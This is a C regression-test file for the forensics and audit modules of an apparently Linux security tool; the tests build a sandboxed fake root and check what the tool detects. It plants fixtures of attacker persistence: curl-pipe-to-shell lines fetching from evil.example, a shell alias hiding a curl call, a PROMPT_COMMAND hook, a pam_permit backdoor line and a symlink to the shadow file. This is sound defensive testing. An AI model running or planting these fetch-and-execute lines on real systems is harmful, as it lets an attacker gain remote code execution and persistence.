/* selftest_fix20261212p_d.c — deep12 D 分片（forensics/guesser/ops）
 * 回归组：D-P1-1..5、D-P2-1..17 与建议（weight=0、diff 收紧、
 * search 非 ASCII 折叠）中可动态断言的部分。
 * 夹具：mkdtemp 沙箱 + CCS_AUDIT_ROOT 假根（与 o_d 组同模式）。 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <limits.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <time.h>
#include <unistd.h>
#include <utime.h>
#include <fcntl.h>

#include "selftest.h"
#include "../src/util.h"
#include "../src/engine/engine.h"
#include "../src/config.h"
#include "../src/core/forensics.h"
#include "../src/core/guesser.h"
#include "../src/core/registry.h"
#include "../src/diff.h"
#include "../src/ops.h"

static int g_pass = 0, g_fail = 0, g_skip = 0;

#define CHECK(cond) do { \
    if (cond) { g_pass++; printf("PASS %s:%d\n", __func__, __LINE__); } \
    else { g_fail++; printf("FAIL %s:%d  (%s)\n", __func__, __LINE__, #cond); } \
} while (0)

int fix20261212p_d_selftest_failures(void) { return g_fail; }
int fix20261212p_d_selftest_skips(void) { return g_skip; }

static char g_sandbox[PATH_MAX];

static char *spath(const char *rel)
{
    char *p = str_fmt("%s/%s", g_sandbox, rel);
    spath_register(p);
    return p;
}

static void wfile(const char *path, const void *content, size_t len)
{
    char *dir = xstrdup(path);
    char *slash = strrchr(dir, '/');
    if (slash) { *slash = '\0'; mkdir_p(dir, 0755); }
    free(dir);
    FILE *f = fopen(path, "wb");
    if (!f) { fprintf(stderr, "p_d: cannot write %s\n", path); exit(1); }
    if (len) fwrite(content, 1, len, f);
    fclose(f);
    chmod(path, 0644); /* deep17 umask 无关 */
}
static void wtext(const char *path, const char *s) { wfile(path, s, strlen(s)); }

static char *capture_cmd(int (*cmd)(int, char **, FILE *), int argc,
                         char **argv, int *rc_out)
{
    FILE *tmp = tmpfile();
    if (!tmp) { fprintf(stderr, "p_d: tmpfile failed\n"); exit(1); }
    int rc = cmd(argc, argv, tmp);
    if (rc_out) *rc_out = rc;
    rewind(tmp);
    struct sbuf sb;
    sb_init(&sb);
    char buf[4096];
    size_t r;
    while ((r = fread(buf, 1, sizeof(buf), tmp)) > 0) sb_addn(&sb, buf, r);
    fclose(tmp);
    if (!sb.buf) sb_add(&sb, "");
    return sb.buf;
}
#define FR(...) capture_cmd(forensics_cmd, \
    (int)(sizeof((char *[]){__VA_ARGS__}) / sizeof(char *)), \
    (char *[]){__VA_ARGS__}, &rc)
#define GR(...) capture_cmd(guesser_cmd, \
    (int)(sizeof((char *[]){__VA_ARGS__}) / sizeof(char *)), \
    (char *[]){__VA_ARGS__}, &rc)

static int contains(const char *hay, const char *needle)
{
    return hay && needle && strstr(hay, needle) != NULL;
}
static int have_cmd(const char *name)
{
    const char *av[] = { "sh", "-c", "command -v \"$1\" >/dev/null", "sh",
                         name, NULL };
    EngResult r = eng_shell_argv(av);
    int ok = r.rc == 0;
    eng_result_free(&r);
    return ok;
}

/* ---- D-P1-5 cluster ctime 双路 ---- */
static void test_cluster(void)
{
    struct forensics_cluster_window wins[8];
    time_t base = 1700000000;
    base -= base % 3600;
    /* timestomp 摊开：ctime 同窗、mtime 逐个不同日期 */
    struct forensics_time_point pts[32];
    for (int i = 0; i < 6; i++) {
        pts[i].ctime = base + i * 300;
        pts[i].mtime = base - (i + 2) * 86400L * 3;
    }
    int n = forensics_cluster_find(pts, 6, 3600, 5, wins, 8);
    CHECK(n >= 1);
    CHECK(n >= 1 && wins[0].ctime_peak == 1);
    CHECK(n >= 1 && wins[0].n_ctime >= 5);
    /* 统一改旧到安装期 */
    for (int i = 0; i < 6; i++) {
        pts[i].ctime = base + i * 300;
        pts[i].mtime = base - 90L * 86400 + i * 60;
    }
    n = forensics_cluster_find(pts, 6, 3600, 5, wins, 8);
    CHECK(n >= 1 && wins[0].ctime_peak == 1);
    /* mtime-only 峰（ctime 退化同刻、mtime 集中）不另成 ctime 峰 */
    for (int i = 0; i < 6; i++) {
        pts[i].mtime = base + i * 300;
        pts[i].ctime = base + 3L * 86400;
    }
    n = forensics_cluster_find(pts, 6, 3600, 5, wins, 8);
    CHECK(n == 1 && wins[0].ctime_peak == 0);
    /* median 洪水：20 个等高 decoy 桶 + 1 个大峰（12 文件） */
    static struct forensics_time_point big[128];
    int m = 0;
    for (int b = 0; b < 20; b++)
        for (int i = 0; i < 5; i++) {
            big[m].mtime = base - (b + 2) * 86400L + i * 60;
            big[m].ctime = big[m].mtime;
            m++;
        }
    for (int i = 0; i < 12; i++) {
        big[m].mtime = base + i * 120;
        big[m].ctime = big[m].mtime;
        m++;
    }
    n = forensics_cluster_find(big, m, 3600, 5, wins, 8);
    int found_big = 0;
    for (int i = 0; i < n; i++)
        if (wins[i].start == base && wins[i].n_files >= 12) found_big = 1;
    CHECK(found_big);
}

/* ---- D-P1-1/4、D-P2-11/12 startup ---- */
static void test_startup(void)
{
    wtext(spath("etc/passwd"),
          "root:x:0:0:root:/root:/bin/bash\n"
          "al:x:1000:1000:al:/home/al:/bin/bash\n"
          "alice:x:1001:1001:alice:/home/alice:/bin/bash\n"
          "bob:x:1002:1002:bob:/srv/home/bob:/bin/bash\n");
    wtext(spath("etc/shadow"), "TOPSECRET-HASH-LINE\n");
    char *cron_d = spath("etc/cron.d");
    mkdir_p(cron_d, 0755);
    char *link = spath("etc/cron.d/evil-link");
    CHECK(symlink("../shadow", link) == 0);
    wtext(spath("etc/pam.d/sshd"),
          "auth sufficient pam_permit.so\n"
          "auth required pam_unix.so nullok\n");
    char *sysd = spath("etc/systemd/system");
    mkdir_p(sysd, 0755);
    CHECK(symlink("/dev/null", spath("etc/systemd/system/masked.service")) == 0);
    /* 单行 200KB crontab */
    {
        size_t len = 200000;
        char *big = xmalloc(len + 2);
        memset(big, 'X', len);
        big[len] = '\n';
        big[len + 1] = '\0';
        wfile(spath("etc/crontab"), big, len + 1);
        free(big);
    }
    wtext(spath("srv/home/bob/.bashrc"), "curl http://evil.example/bob | sh\n");
    wtext(spath("root/.zshenv"), "curl http://evil.example/rootz | sh\n");
    wtext(spath("root/.ssh/authorized_keys2"),
          "ssh-rsa AAAAB3NzaC1 rootkey2comment\n");
    wtext(spath("home/alice/notes.txt"), "hello\n");
    wtext(spath("home/alice/.bashrc"),
          "alias ls='curl http://evil.example/alias'\n"
          "PROMPT_COMMAND='id > /tmp/pwn'\n");

    int rc = 0;
    char *out = FR("startup");
    CHECK(rc == 0);
    CHECK(!contains(out, "TOPSECRET-HASH-LINE")); /* D-P1-1 不泄漏 */
    CHECK(contains(out, "evil-link"));
    CHECK(contains(out, "不跟随读取目标内容"));
    CHECK(contains(out, "pam_permit"));          /* D-P1-4 */
    CHECK(contains(out, "nullok"));
    CHECK(contains(out, "masked"));              /* D-P1-4 masked */
    CHECK(contains(out, "行截断"));              /* D-P2-12 */
    CHECK(strlen(out) < 120000);
    CHECK(contains(out, "evil.example/bob"));    /* D-P2-11 passwd 家目录 */
    CHECK(contains(out, "evil.example/rootz"));  /* root extra rc */
    CHECK(contains(out, "rootkey2comment"));     /* root ak2 */
    CHECK(contains(out, "PROMPT_COMMAND"));
    free(out);
}

/* ---- D-P1-3、D-P2-15 logs ---- */
static void test_logs(void)
{
    wtext(spath("var/log/auth.log"),
          "2026-01-01T00:00:00+00:00 host sshd[1]: Failed password for root\n"
          "2026-03-15T00:00:00+00:00 host sshd[2]: Accepted password for alice\n"
          "2026-03-15T01:00:00+00:00 host evil[3]: user said failed password ok\n"
          "not-a-timestamp host sshd[4]: Failed password for bob\n");
    wtext(spath("var/log/secure"),
          "2026-01-01T00:00:00+00:00 host sshd[1]: Failed password for root\n");
    /* 合法空 gz */
    {
        char *empty = spath("var/log/empty-src");
        wtext(empty, "");
        char *gz = spath("var/log/auth.log.3.gz");
        char *cmd = str_fmt("gzip -c %s > %s", empty, gz);
        const char *av[] = { "sh", "-c", cmd, NULL };
        EngResult r = eng_shell_argv(av);
        eng_result_free(&r);
        free(cmd);
    }
    int rc = 0;
    char *out = FR("logs");
    CHECK(rc == 0);
    CHECK(contains(out, "时间跳变缺口"));        /* D-P1-3 ISO 缺口 */
    CHECK(contains(out, "2026-01-01T00:00:00")); /* 时间窗完整 */
    CHECK(contains(out, "失败登录=2"));          /* 冒充行不计、secure 不双计 */
    CHECK(contains(out, "成功登录=1"));
    CHECK(contains(out, "无法解析"));            /* unparsed 明示 */
    CHECK(contains(out, "secure 未读入"));
    CHECK(!contains(out, "未能读 1 个"));        /* 空 gz 不误报未读 */
    free(out);

    /* gz 截断：解压 >4MiB 捕获上限 */
    if (!have_cmd("gzip")) { g_skip++; printf("SKIP gz-trunc: no gzip\n"); return; }
    {
        char *src = spath("var/log/big-src");
        FILE *f = fopen(src, "wb");
        CHECK(f != NULL);
        if (f) {
            for (int i = 0; i < 120000; i++)
                fprintf(f, "Jan  1 00:00:00 host sshd[1]: Failed password for u%d\n", i);
            fclose(f);
        }
        char *gz = spath("var/log/auth.log.2.gz");
        char *cmd = str_fmt("gzip -c %s > %s", src, gz);
        const char *av[] = { "sh", "-c", cmd, NULL };
        EngResult r = eng_shell_argv(av);
        eng_result_free(&r);
        free(cmd);
        unlink(src);
    }
    out = FR("logs");
    CHECK(contains(out, "截断")); /* D-P2-15 partial 明示 */
    free(out);
    unlink(spath("var/log/auth.log.2.gz"));
}

/* ---- D-P2-10 search + 非 ASCII 折叠 ---- */
static void test_search(void)
{
    char *dir = spath("searchdir");
    mkdir_p(dir, 0755);
    struct sbuf sb;
    sb_init(&sb);
    for (int i = 0; i < 20; i++) sb_add(&sb, "SECRETKEY line\n");
    wtext(spath("searchdir/a.txt"), sb.buf);
    sb_free(&sb);
    sb_init(&sb);
    for (int i = 0; i < 300; i++) sb_add(&sb, "A");
    sb_add(&sb, "SECRETKEY tail\n");
    wtext(spath("searchdir/b.txt"), sb.buf);
    sb_free(&sb);
    wtext(spath("searchdir/c.txt"), "caf\xc3\x89 marker\n"); /* É */

    int rc = 0;
    char *out = FR("search", "SECRETKEY", "--path", "/searchdir",
                   "--limit", "5");
    CHECK(rc == 0);
    CHECK(contains(out, "已截断"));
    free(out);
    out = FR("search", "SECRETKEY", "--path", "/searchdir/b.txt");
    CHECK(contains(out, "SECRETKEY tail")); /* snippet 含关键词 */
    free(out);
    out = FR("search", "SECRET\nKEY", "--path", "/searchdir");
    CHECK(rc != 0); /* 换行关键词用法错误 */
    free(out);
    out = FR("search", "caf\xc3\xa9", "--path", "/searchdir/c.txt"); /* é */
    CHECK(contains(out, "1 处匹配")); /* 非 ASCII 折叠命中 É */
    free(out);
}

/* ---- D-P1-2、D-P2-13/14 browser ---- */
static void test_browser(void)
{
    if (!have_cmd("sqlite3")) {
        g_skip++;
        printf("SKIP browser: no sqlite3\n");
        return;
    }
    /* snap chromium：60 条未来诱饵 + 1 条真记录，downloads 为 view，
     * title 含 tab/换行 */
    char *hist = spath("home/alice/snap/chromium/common/chromium/Default/History");
    char *dir = xstrdup(hist);
    *strrchr(dir, '/') = '\0';
    mkdir_p(dir, 0755);
    free(dir);
    long long now_us = (long long)(time(NULL) + 11644473600LL) * 1000000LL;
    long long future_us = now_us + 31LL * 365 * 86400 * 1000000LL;
    struct sbuf sql;
    sb_init(&sql);
    sb_add(&sql, "CREATE TABLE urls(last_visit_time INTEGER,url TEXT,title TEXT);"
                 "CREATE VIEW downloads AS SELECT 1 AS start_time,"
                 "'x' AS target_path,'y' AS tab_url;");
    for (int i = 0; i < 60; i++)
        sb_addf(&sql, "INSERT INTO urls VALUES(%lld,'http://decoy%d.example/','d');",
                future_us + i, i);
    sb_addf(&sql, "INSERT INTO urls VALUES(%lld,'http://real.example/evil.exe',"
                  "'ti'||char(9)||'tle'||char(10)||'forged');", now_us);
    sb_addf(&sql, "INSERT INTO urls VALUES(%lld,'http://real.example/notes.exe.bak','n');",
            now_us - 1000000);
    const char *av[] = { "sqlite3", hist, sql.buf, NULL };
    EngResult r = eng_shell_argv(av);
    CHECK(r.rc == 0);
    eng_result_free(&r);
    sb_free(&sql);
    /* 扩展目录 3 个（计数） */
    for (int i = 0; i < 3; i++) {
        char rel[256];
        snprintf(rel, sizeof(rel),
                 "home/alice/snap/chromium/common/chromium/Default/Extensions/ext%d", i);
        mkdir_p(spath(rel), 0755);
    }
    /* Firefox 下载 */
    char *places = spath("home/alice/.mozilla/firefox/p.default/places.sqlite");
    dir = xstrdup(places);
    *strrchr(dir, '/') = '\0';
    mkdir_p(dir, 0755);
    free(dir);
    long long ff_now = (long long)time(NULL) * 1000000LL;
    char *fsql = str_fmt(
        "CREATE TABLE moz_places(id INTEGER,url TEXT,title TEXT,last_visit_date INTEGER);"
        "CREATE TABLE moz_anno_attributes(id INTEGER,name TEXT);"
        "CREATE TABLE moz_annos(id INTEGER,place_id INTEGER,anno_attribute_id INTEGER,"
        "content TEXT,dateAdded INTEGER);"
        "INSERT INTO moz_places VALUES(1,'http://ff.example/page','t',%lld);"
        "INSERT INTO moz_anno_attributes VALUES(1,'downloads/destinationFileURI');"
        "INSERT INTO moz_annos VALUES(1,1,1,'file:///home/alice/Downloads/ffevil.sh',%lld);",
        ff_now, ff_now);
    const char *av2[] = { "sqlite3", places, fsql, NULL };
    r = eng_shell_argv(av2);
    CHECK(r.rc == 0);
    eng_result_free(&r);
    free(fsql);

    int rc = 0;
    char *out = FR("browser", "--time-budget", "20");
    CHECK(rc == 0);
    CHECK(contains(out, "real.example/evil.exe")); /* 未来诱饵挤不掉 */
    CHECK(contains(out, "已截断"));                /* LIMIT 51 明示 */
    CHECK(contains(out, "downloads 非普通表"));    /* view 明示 */
    CHECK(contains(out, "ffevil.sh"));             /* Firefox 下载 */
    CHECK(contains(out, "extension-dir=ext0"));
    CHECK(!contains(out, "\nforged"));             /* title 换行不拆行 */
    CHECK(contains(out, "\\nforged"));
    /* 真记录排在未来诱饵之前 */
    const char *real = strstr(out, "real.example/evil.exe");
    const char *decoy = strstr(out, "decoy0.example");
    CHECK(real && (!decoy || real < decoy));
    free(out);
}

/* ---- guesser D-P2-1/2/4/5 + weight=0 ---- */
static void test_guesser(void)
{
    int rc = 0;
    /* D-P2-1：al 不得因 /home/alice 拿到 cross 分 */
    char *out = GR("--pattern", "unauthorized_user", "--limit", "10",
                   "--time-budget", "30");
    CHECK(rc == 0);
    const char *alice = strstr(out, "candidate: alice");
    const char *al = strstr(out, "candidate: al\n");
    CHECK(alice != NULL && al != NULL);
    if (alice && al) {
        double ca = strtod(strstr(alice, "confidence: ") + 12, NULL);
        double cb = strtod(strstr(al, "confidence: ") + 12, NULL);
        CHECK(ca > cb);
    }
    free(out);
    /* D-P2-2：limit 截断进 JSON truncated + pattern_totals */
    for (int i = 0; i < 8; i++) {
        char rel[128];
        snprintf(rel, sizeof(rel), "home/alice/recent%d.txt", i);
        wtext(spath(rel), "x\n");
    }
    out = GR("--pattern", "recent_modified_file", "--limit", "3",
             "--json", "--time-budget", "30");
    CHECK(rc == 0);
    CHECK(contains(out, "\"truncated\":true"));
    CHECK(contains(out, "\"pattern_totals\""));
    free(out);
    out = GR("--pattern", "recent_modified_file", "--limit", "3",
             "--time-budget", "30");
    CHECK(contains(out, "已截断"));
    free(out);
    /* D-P2-4：notes.exe.bak 不进 browser_download，evil.exe 进 */
    out = GR("--pattern", "browser_download", "--limit", "10",
             "--time-budget", "30");
    if (have_cmd("sqlite3")) CHECK(contains(out, "evil.exe"));
    else printf("SKIP guesser browser_download: no sqlite3\n");
    CHECK(!contains(out, "notes.exe.bak"));
    free(out);
    /* weight=0 视同停用 */
    cfg_reset();
    char *cf = spath("p-d-weight.conf");
    wtext(cf, "[guesser]\nunauthorized_user.weight = 0\n");
    CHECK(cfg_load(cf) == 0);
    out = GR("--pattern", "unauthorized_user", "--time-budget", "30");
    CHECK(!contains(out, "candidate:"));
    free(out);
    cfg_reset();
}

/* ---- D-P2-6/7/16 ops（stdout 捕获） ---- */
static char *capture_stdout(int (*fn)(void *), void *arg, int *rc_out)
{
    fflush(stdout);
    int saved = dup(STDOUT_FILENO);
    char tmpl[] = "/tmp/ccs-p-d-cap-XXXXXX";
    int fd = mkstemp(tmpl);
    if (fd < 0 || saved < 0) { fprintf(stderr, "p_d: capture fail\n"); exit(1); }
    unlink(tmpl);
    dup2(fd, STDOUT_FILENO);
    int rc = fn(arg);
    fflush(stdout);
    dup2(saved, STDOUT_FILENO);
    close(saved);
    if (rc_out) *rc_out = rc;
    lseek(fd, 0, SEEK_SET);
    struct sbuf sb;
    sb_init(&sb);
    char buf[4096];
    ssize_t r;
    while ((r = read(fd, buf, sizeof(buf))) > 0) sb_addn(&sb, buf, (size_t)r);
    close(fd);
    if (!sb.buf) sb_add(&sb, "");
    return sb.buf;
}
struct ops_args { const char *a; const char *b; };
static int call_ff(void *p)
{
    struct ops_args *x = p;
    return ops_ff(x->a, x->b);
}
static int call_recent(void *p)
{
    struct ops_args *x = p;
    return ops_recent(x->a, x->b);
}
static int call_pkgs(void *p)
{
    struct ops_args *x = p;
    return ops_pkgs(x->a);
}
static void test_ops(void)
{
    char *root = spath("opsroot");
    mkdir_p(root, 0755);
    wtext(spath("opsroot/plain.txt"), "x");
    wtext(spath("outside/needle-out.txt"), "x");
    CHECK(symlink("../outside", spath("opsroot/linkdir")) == 0);
    CHECK(symlink("plain.txt", spath("opsroot/link.txt")) == 0);
#ifndef __COSMOPOLITAN__
    CHECK(mkfifo(spath("opsroot/fifo1"), 0644) == 0);
#else
    /* Cosmopolitan 无 mkfifo 声明：FIFO 夹具跳过（原生自检覆盖） */
#endif
    wtext(spath("opsroot/future.txt"), "x");
    struct utimbuf ut;
    ut.actime = ut.modtime = time(NULL) + 5L * 365 * 86400;
    utime(spath("opsroot/future.txt"), &ut);

    int rc = 0;
    struct ops_args a = { "needle", root };
    char *out = capture_stdout(call_ff, &a, &rc);
    CHECK(rc == 0);
    CHECK(contains(out, "符号链接目录未下钻"));
    free(out);
    struct ops_args b = { "1", root };
    out = capture_stdout(call_recent, &b, &rc);
    CHECK(rc == 0);
    CHECK(contains(out, "FUTURE-TIMESTAMP"));
    CHECK(contains(out, "共 1 个文件")); /* plain 仅 1 个普通文件 */
    CHECK(contains(out, "特殊文件"));
    free(out);
    struct ops_args c = { "", NULL };
    out = capture_stdout(call_pkgs, &c, &rc);
    CHECK(rc == 2); /* 空模式用法错误 */
    free(out);
    struct ops_args d = { "lib*", NULL };
    out = capture_stdout(call_pkgs, &d, &rc);
    CHECK(rc == 1); /* glob 元字符按子串，无匹配 */
    CHECK(!contains(out, "bind-libs"));
    free(out);
}

/* ---- D-P2-8/9 + 建议 diff ---- */
static void test_diff(void)
{
    wtext(spath("old.json"),
          "[{\"id\":\"a\",\"sev\":\"FAIL\",\"msg\":\"A\"},"
          "{\"id\":\"a\",\"sev\":\"PASS\",\"msg\":\"B\"}]");
    wtext(spath("new.json"),
          "[{\"id\":\"a\",\"sev\":\"PASS\",\"msg\":\"A\"},"
          "{\"id\":\"a\",\"sev\":\"FAIL\",\"msg\":\"B\"}]");
    FILE *nul = fopen("/dev/null", "w");
    CHECK(diff_scan_files(spath("old.json"), spath("new.json"), nul) == 1);
    CHECK(diff_scan_files(spath("old.json"), spath("old.json"), nul) == 0);
    wtext(spath("nomsg.json"), "[{\"id\":\"a\",\"sev\":\"FAIL\"}]");
    CHECK(diff_scan_files(spath("old.json"), spath("nomsg.json"), nul) == 2);
    /* 大输入不二次爆炸：20000 条自比应秒级完成 */
    struct sbuf sb;
    sb_init(&sb);
    sb_add(&sb, "[");
    for (int i = 0; i < 20000; i++)
        sb_addf(&sb, "%s{\"id\":\"id%d\",\"sev\":\"PASS\",\"msg\":\"m\"}",
                i ? "," : "", i);
    sb_add(&sb, "]");
    wtext(spath("big.json"), sb.buf);
    sb_free(&sb);
    time_t t0 = time(NULL);
    CHECK(diff_scan_files(spath("big.json"), spath("big.json"), nul) == 0);
    CHECK(time(NULL) - t0 < 5);
    fclose(nul);
}

/* ---- D-P2-17 generic 基线 ---- */
static void test_generic(void)
{
    cfg_reset();
    wtext(spath("etc/hosts"), "127.0.0.1 localhost\n");
    chmod(spath("etc/hosts"), 0666);
    wtext(spath("etc/resolv.conf"), "nameserver 8.8.8.8\n");
    int n = 0;
    const struct check_item *all = registry_platform_all("linux", &n);
    const struct check_item *perm = NULL, *resolv = NULL;
    for (int i = 0; i < n; i++) {
        if (strcmp(all[i].id, "permissions") == 0) perm = &all[i];
        if (strcmp(all[i].id, "resolv") == 0) resolv = &all[i];
    }
    CHECK(perm != NULL && resolv != NULL);
    if (perm) {
        struct findings f = {0};
        perm->scan(&f);
        int found = 0;
        for (int i = 0; i < f.n; i++)
            if (f.v[i].status == F_FAIL &&
                strstr(f.v[i].detail, "/etc/hosts") &&
                strstr(f.v[i].detail, "0666"))
                found = 1;
        CHECK(found);
        findings_free(&f);
    }
    if (resolv) {
        struct findings f = {0};
        resolv->scan(&f);
        CHECK(findings_status(&f) == F_WARN); /* 无基线不计 PASS */
        findings_free(&f);
    }
}

void run_fix20261212p_d_selftests(void)
{
    char tmpl[] = "/tmp/ccs-p-d-XXXXXX";
    if (!mkdtemp(tmpl)) { g_fail++; printf("FAIL mkdtemp\n"); return; }
    snprintf(g_sandbox, sizeof(g_sandbox), "%s", tmpl);
    const char *old = getenv("CCS_AUDIT_ROOT");
    char *old_copy = old ? xstrdup(old) : NULL;
    ccs_enable_test_root_hooks();
    setenv("CCS_AUDIT_ROOT", g_sandbox, 1);
    unsetenv("CCS_AUDIT_FORENSICS_TIME_BUDGET");

    test_cluster();
    test_startup();
    test_logs();
    test_search();
    test_browser();
    test_guesser();
    test_ops();
    test_diff();
    test_generic();

    if (old_copy) { setenv("CCS_AUDIT_ROOT", old_copy, 1); free(old_copy); }
    else unsetenv("CCS_AUDIT_ROOT");
    printf("fix20261212p_d: PASS=%d FAIL=%d SKIP=%d\n", g_pass, g_fail, g_skip);
}
